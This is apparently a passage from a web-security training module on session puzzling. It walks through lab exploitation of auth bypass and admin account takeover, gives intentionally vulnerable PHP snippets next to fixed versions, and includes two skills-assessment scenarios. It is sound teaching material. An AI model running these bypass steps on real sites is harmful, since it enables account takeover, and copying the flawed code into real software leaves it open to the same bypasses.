When analyzing the network traffic generated during a password reset flow, we can see that there are multiple steps:

- In the first step, we provide the user name
- In the second step, we provide the answer to the security question
- In the third step, we provide the new password

Since these steps are handled in subsequent HTTP requests and the answers to the previous steps are not included in the follow-up requests, we can deduce that session variables are used to store user information. More specifically, when we supply the response to the security question, our request does not contain the username. However, the backend needs to know our user information to verify that our response was correct. Therefore, it is likely that user information was stored in the session variables:

![HTTP POST request to /reset_2.php on csv_authbypass.htb. Includes answer 4 and session cookie. Response is 302 Found, redirects to reset_3.php.](images/module-189-036.png)

We can verify this by sending the same request again without the session cookie. We are now getting redirected back to the login page, and a new session is created:

![HTTP POST request to /reset_2.php on csv_authbypass.htb. Includes answer 4. Response is 302 Found, sets session cookie, and redirects to login.php.](images/module-189-035.png)

So, after analyzing the traffic, we now know that session variables are used in the multi-part password reset flow to store information about the user. The next question is: how do we identify and exploit a vulnerability?

---

## Exploitation

In the previous subsection, we identified that the first step of the password reset process makes the backend store user information in session variables. How could we exploit that?

The first approach could be to attempt to bypass the security question altogether. We can first send the username `admin` to the endpoint `/reset_1.php`, which would cause the web server to store the admin user in the session variables. If there is no additional check, we could maybe access the password reset endpoint `/reset_3.php` directly, skipping the security question. Let's try this by first setting our username to `admin` with the following request:

![HTTP POST request to /reset_1.php on csv_authbypass.htb. Includes username admin. Response is 302 Found, sets session cookie, and redirects to reset_2.php.](images/module-189-034.png)

We can see that we get a fresh session cookie and are redirected to the second step. Let's now use that session to attempt a password reset directly at `/reset_3.php`, thereby skipping the security question:

![HTTP POST request to /reset_3.php on csv_authbypass.htb. Includes password P@ssw0rd!. Response is 302 Found, redirects to login.php with message "Please complete Phase 2 first".](images/module-189-033.png)

The web server informs us that we need to complete phase 2 (the security question) first and redirects us back to the login page. So that apparently did not work.

Another potential vulnerability is the reuse of the same session variable for both the password reset and authentication processes. If successful authentication stores the logged-in user in the same session variable that the web server uses for the password reset process, we might be able to bypass authentication entirely.

To test for that, click on `Forgot Password?` and enter the username `admin`. Afterward, access the post-login endpoint at `/profile.php` directly. We are now logged in as the admin user by exploiting our first session puzzling vulnerability.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Make sure that you understand why this vulnerability exists on the backend. The web server checks whether a user is logged in by checking whether the session variables contain a valid username. However, the same session variable is used in the password reset process, allowing us to set the username with the password reset functionality and then bypass the authentication check. </p>
    </div>
</div>

In simplified code, the vulnerability manifests as follows. The first phase of the password reset process in `reset_1.php` sets the session variable `Username` to the username provided by the user:

```php
<SNIP>

if(isset($_POST['Submit'])){
	$_SESSION['Username'] = $_POST['Username'];
	header("Location: reset_2.php");
	exit;
}

<SNIP>
```

The authentication process utilizes the same session variable, and authentication in `profile.php` only checks if this session variable is set:

```php
<SNIP>

if(!isset($_SESSION['Username'])){
    header("Location: login.php");
	exit;
  }

<SNIP>
```


# Premature Session Population (Auth Bypass)

The second instance of session puzzling does not result from common session variables, as in the previous example, but rather from the premature population of session variables. This means the web server stores data in session variables before a process is complete or its result is known. In our example case, this leads to an authentication bypass.

---

## Identification

When starting the exercise below, we are presented with a slightly altered application compared to the previous section. The `Forgot Password?` functionality has been removed, simplifying the web application.

Let's start by analyzing the login process, as we already know that it stores data in session variables. After a successful login, we are redirected to `/profile.php`, which displays account information similar to that in the previous section. However, the login flow for a failed login attempt is slightly different. We are redirected to `/login.php?failed=1` and the login page displays an error message:

![Sign-in page with fields for username and password, "Remember me" checkbox, and "Sign in" button. Warning message: "Login failed for user admin".](images/module-189-043.png)

This is interesting, as the redirect results in a separate request, to which the response contains the username sent in the login request. Since the request triggered by the redirect does not contain the username in any parameter, we can deduce that the web server stores the user in session variables. We can confirm this by sending a request to `/login.php?failed=1` without a valid session cookie and observing how the error message changes:

![HTTP GET request to /login.php?failed=1 on psp_authbypass.htb. Response includes HTML with a dismissible alert: "Warning! Login failed for user!".](images/module-189-042.png)

We can see that the error message has changed and no longer contains a username. This confirms that session variables are used to store the user, even for a failed login attempt.

---

## Exploitation

We identified that the session variables are populated even when the login attempt fails. If the web server does not properly clear the session variable, we should be able to access the post-login page even after a failed login attempt. However, sending a request to `/profile.php` after a failed login attempt does not work, as we are just redirected back to the login view.

Since a failed login results in a redirect to `/login.php?failed=1`, it is possible that the web server only cleans up the session variable when the `failed` parameter is set. So we could bypass authentication by attempting an invalid login, then dropping the redirect, and finally accessing the post-login page. To do so, we first attempt an invalid login for the `admin` user:

![HTTP POST request to /login.php on psp_authbypass.htb. Includes username admin and password asd. Response is 302 Found, sets session cookie, and redirects to login.php?failed=1.](images/module-189-041.png)

We can then take note of the session cookie and use it to access the application as the admin user:

![HTTP GET request to /profile.php on psp_authbypass.htb with session cookie. Response shows status "logged in" with username "admin".](images/module-189-040.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Again, make sure that it is clear why this vulnerability exists. The web server populates the session variable prematurely before the login process is complete to display the username in the warning. The session variable is only cleared after a redirect, which an attacker can drop, leading to an authentication bypass. </p>
    </div>
</div>

In simplified code, the vulnerability results like this. The login process sets the session variables that determine whether a user is authenticated before the result of the authentication is known, which is before the user's password is checked. The variables are only unset if the redirect to `/login.php?failed=1` is sent:

```php
<SNIP>

if(isset($_POST['Submit'])){
	$_SESSION['Username'] = $_POST['Username'];
	$_SESSION['Active'] = true;

	// check user credentials
	if(login($_POST['Username'], $_POST['Password'])) {
	    header("Location: profile.php");
	    exit;

	} else {
	    header("Location: login.php?failed=1");
        exit;
    }
}
if (isset($_GET['failed'])) {
	$_SESSION = [];
	session_destroy();
    session_start();
}

<SNIP>
```


# Common Session Variables (Account Takeover)

In our final example of session puzzling, we will encounter a more complex application that more closely illustrates how such a vulnerability may occur in real life. In this case, we cannot simply bypass authentication due to improper handling of the session variable used for authenticating the user. Instead, the session variables are used to store information for two different processes offered by the website, and these processes can be combined, leading to account takeover. In real-world engagements, session puzzling vulnerabilities often hide behind a complex series of intertwined processes, and we often need to identify them by trial and error if we don't have access to the web application's source code.

---

## Identification

As in the previous sections, we will begin by analyzing the web application for the use of session variables to identify potential points of session puzzling. The web application contains processes for user registration and password reset. While doing the user registration process, we can see that it consists of three phases:

![User Registration Phase 3 page asking to confirm information: Username "testuser", Password, Description "testdescription", Security Question "What is 1+1?", Answer "2", Phone Number "1234567890", Address "12345 Testcity". Includes "Register" button.](images/module-189-050.png)

Each phase has its own URL at `/register_1.php`, `/register_2.php`, and `/register_3.php`. Attempting to skip ahead and accessing `/register_3.php` directly results in an error message:

![Sign-in page with fields for username and password, "Remember me" checkbox, and "Sign in" button. Links for "Register new User" and "Forgot Password?". Warning message: "Please complete Phase 2 first".](images/module-189-049.png)

When we complete the password reset process, we notice that it also consists of three phases with a similar URL structure. In the third and final phase, we can set a new password for the user:

![Password Reset Phase 3 page with input field for new password and "Submit" button.](images/module-189-048.png) 

If the current phase is stored in session variables, it may be possible to confuse the web application by performing user registration and password reset concurrently. Just as in the previous sections, we can confirm that the phase is indeed stored in session variables by examining the network traffic. Let's start by completing the first phase of the password reset process for the provided user. Take note of the session cookie:

![HTTP POST request to /reset_1.php on csv_accounttakeover.htb. Includes username htb-stdnt. Response is 302 Found, sets session cookie, and redirects to reset_2.php.](images/module-189-047.png)

Afterward, we attempt to proceed to the second step of the reset phase with an invalid session cookie. The web server responds with an error message indicating that we have not completed phase 1:

![HTTP POST request to /reset_2.php on csv_accounttakeover.htb. Includes answer 4 and invalid session cookie. Response is 302 Found, redirects to login.php with message "Please complete Phase 1 first".](images/module-189-046.png)

Now, to confirm that our valid session contains the information that we completed the first phase, we can insert our valid session cookie from the first request:

![HTTP POST request to /reset_2.php on csv_accounttakeover.htb. Includes answer 4 and session cookie. Response is 302 Found, redirects to reset_3.php.](images/module-189-045.png)

We are now redirected to the third phase. This confirms that the phase is stored in the session variable that corresponds to our session.

---

## Exploitation

We know that the phase we are currently in is stored in the session variable. For an exploit, let's determine potential targets in the web application. We want to access the admin account, so the password reset functionality seems like the obvious choice. Here is an overview of the three phases:

- First phase: Provide the username
- Second phase: Answer the security question
- Third phase: Reset the password

Since we do not know the answer to the admin account's security question, a potential exploit would be to provide the username in the first step, then skip to the third step to reset the password without ever answering the security question. Doing this directly is not possible because the phase is stored in the session variable. However, if the same session variable is reused to store the phase of the registration process, we could manipulate it to skip the security question with the following sequence of actions:

- Do the first phase of the password reset process for the `admin` account
- Complete phases 1 and 2 of the registration process, marking them complete in our session
- Access `/reset_3.php` to set the password of the admin account

Doing so successfully resets the admin password:

![HTTP POST request to /reset_3.php on csv_accounttakeover.htb. Includes password newadminpw and session cookie. Response is 302 Found, redirects to login.php.](images/module-189-044.png)

This session puzzling vulnerability results from reusing the same session variable to store the phase of two different processes. If these processes are executed concurrently, it is possible to bypass the security question in the password reset process, thereby leading to account takeover.

Let's examine a simplified code snippet again to illustrate how the vulnerability occurs. The registration process uses the session variable `Phase` to track the user's current phase in the registration process, preventing them from skipping ahead until previous phases are completed. Here is a simplified code snippet from `register_1.php`:

```php
<SNIP>

if(isset($_POST['Submit'])){
    $_SESSION['reg_username'] = $_POST['Username'];  
    $_SESSION['reg_desc'] = $_POST['Description'];  
    $_SESSION['reg_pw'] = $_POST['Password'];  
    $_SESSION['reg_question'] = $_POST['Question'];  
    $_SESSION['reg_answer'] = $_POST['Answer'];  

    $_SESSION['Phase'] = 2;
    header("Location: register_2.php");
    exit;
}

<SNIP>
```

The phase is then checked in the following step, `register_2.php`:

```php
<SNIP>

if($_SESSION['Phase'] !== 2){
    header("Location: login.php?msg=Please complete Phase 1 first");
	exit;
};

<SNIP>
```

The vulnerability occurs because the password reset process uses the same session variable `Phase` to keep track of the phase. Thus, it is possible to perform the two processes concurrently and skip the security question to reset the admin user's password. Here is a simplified code snippet from `reset_1.php`:

```php
<SNIP>

if(isset($_POST['Submit'])){
	$user_data = fetch_user_data($_POST['Username']);

    if ($user_data) {
		$_SESSION['reset_username'] = $user_data['username'];
        $_SESSION['Phase'] = 2;
        header("Location: reset_2.php");
        exit;
	}
	
	<SNIP>
}

<SNIP>
```


# Session Puzzling Prevention

After examining various methods for identifying and exploiting session puzzling vulnerabilities, let's discuss how we can protect ourselves from this type of attack. Improper handling of session variables can potentially introduce session puzzling vulnerabilities. In particular, the reuse of session variables, premature session population, or insecure default values for session variables can be sources of session puzzling vulnerabilities.

---

## Insecure Configurations

Session puzzling vulnerabilities can occur in any web application that stores data in session variables. Let's examine a few of the misconfigurations that caused the session puzzling vulnerabilities in the previous sections and how to prevent them.

#### Insecure Defaults

Session puzzling vulnerabilities caused by insecure defaults typically occur when the session is initialized or reset to an inappropriate default value. The following is a simplified example code snippet:

```php
// login
if(check_password($_POST['username'], $_POST['password'])) {
	$_SESSION['user_id'] = get_user_id($_POST['username']);
    header("Location: profile.php");
    die();
} else {
	echo "Unauthorized";
}

// logout
if(isset($_POST['logout'])) {
	$_SESSION['user_id'] = 0;
}
```

Upon login, the web application stores the user ID in a session variable to identify the currently logged-in user. However, when the user logs out, the user ID is set to `0`. This can be an insecure default if the user ID `0` is a valid value.

To prevent this vulnerability, we should not set the variable to a default value, but rather unset the session so that no `user_id` property is present. This corresponds to emptying the session variable completely. In PHP, this can be achieved with the following code:

```php
<SNIP>

// logout
if(isset($_POST['logout'])) {
	session_start();
	session_unset();
	session_destroy();
}
```

#### Common Session Variables

Another issue we have seen in previous sections is the reuse of session variables. Look at the following code for a login function:

```php
if(isset($_POST['Submit'])){
    if(login($_POST['Username'], $_POST['Password'])) {
        $_SESSION['Username'] = $_POST['Username'];

        header("Location: profile.php");
        exit;
    } else {
        <SNIP>
    }
}
```

This web application also implements a password reset functionality with a code similar to the following:

```php
if(isset($_POST['Submit'])){
    $user_data = fetch_user_data($_POST['Username']);

    if ($user_data) {
        $_SESSION['Username'] = $user_data['username'];

        header("Location: security_question.php");
        die();
    }
}
```

If a valid username is entered, the web application stores it in a session variable to fetch the current user's security question in the next step. However, the session variable `Username` is reused in the login process. This means that entering the username during the password reset process populates the same session variable that is used to check whether a user is authenticated, leading to the authentication bypass vulnerabilities we have seen previously.

To prevent this, it is best not to reuse session variables across different processes in a web application, as it can be challenging to track how processes interact and may be combined to bypass individual checks. Additionally, a separate session variable should be used to keep track of whether a user is currently logged in. Following is a simple, improved example:

```php
if(isset($_POST['Submit'])){
    if(login($_POST['Username'], $_POST['Password'])) {
        $_SESSION['auth_username'] = $_POST['Username'];
        $_SESSION['is_logged_in'] = true;

        header("Location: profile.php");
        exit;
    } else {
        <SNIP>
    }
}
```

#### Premature Population

Another common source of session puzzling vulnerabilities is the premature population of session variables, which can occur when placing the session variable assignment outside an intended if-statement or by simply confusing the steps of a process on the web server. Let's examine an example of a login process:

```php
if(isset($_POST['Submit'])){
    $_SESSION['auth_username'] = $_POST['Username'];
    $_SESSION['is_logged_in'] = true;

    if(login($_POST['Username'], $_POST['Password'])) {
        header("Location: profile.php");
        exit;

    } else {
        header("Location: login.php?failed=1");
        exit;
    }
}
if (isset($_GET['failed'])) {
    session_start();
	session_unset();
	session_destroy();
}
```

We can see that the session variables are populated immediately after the form has been submitted. The user is then redirected if the login is successful, and an error message is displayed if it fails. Afterward, the session is destroyed. Due to the premature population of the session variables, the user is thus considered logged in by the web server before the password is checked. This can easily be prevented by ensuring that the session variables are not populated prematurely, but only after the login process has been completed:

```php
if(isset($_POST['Submit'])){
    $_SESSION['login_fail_user'] = $_POST['Username'];

    if(login($_POST['Username'], $_POST['Password'])) {
	    $_SESSION['auth_username'] = $_POST['Username'];
	    $_SESSION['is_logged_in'] = true;
        header("Location: profile.php");
        exit;

    } else {
        header("Location: login.php?failed=1");
        exit;
    }
}
if (isset($_GET['failed'])) {
    session_start();
	session_unset();
	session_destroy();
}
```

---

## General Remarks

The above examples highlight various issues that can lead to session puzzling vulnerabilities. In complex web applications that support multiple processes using session variables, session puzzling can be challenging to identify, even with access to the source code. Therefore, generally preventing session puzzling is not easy. However, there are some general best practices that we should follow when handling session variables:

- Completely unset session variables instead of setting a default value at re-initialization
- Use a single session variable only for a single, dedicated purpose
- Only populate a session variable if all prerequisites are fulfilled and the corresponding process is complete


# HTTP Misconfigurations - Skills Assessment - Easy

---

## Scenario

The security firm `SessionNova Systems` has commissioned an external penetration test of its new web-based Dashboard. Although the company specializes in advanced session management technologies and prides itself on the resilience of its proprietary session-handling framework, SessionNova wants independent assurance that no hidden weaknesses or implementation oversights remain. You have been tasked with evaluating the Dashboard specifically for vulnerabilities related to session handling to determine whether flaws in the session lifecycle could expose sensitive data or compromise user accounts. Try to apply the concepts covered in this module to assess the integrity of the system and identify any weaknesses in its session-management controls.


# HTTP Misconfigurations - Skills Assessment - Hard

---

## Scenario

The digital publishing company `AtlasQuill Media` has commissioned an external penetration test of its Content Management System after deploying a new HTTP caching layer intended to boost site performance and scalability. Although the company is confident that the upgrade will streamline content delivery, it is concerned that misconfigurations or oversights could inadvertently expose sensitive data or allow unauthorized access to restricted content. You have been tasked with evaluating the platform specifically for weaknesses introduced by the new caching system. Try to apply the techniques covered in this module to assess the web application and determine whether the caching implementation undermines the system's overall security.


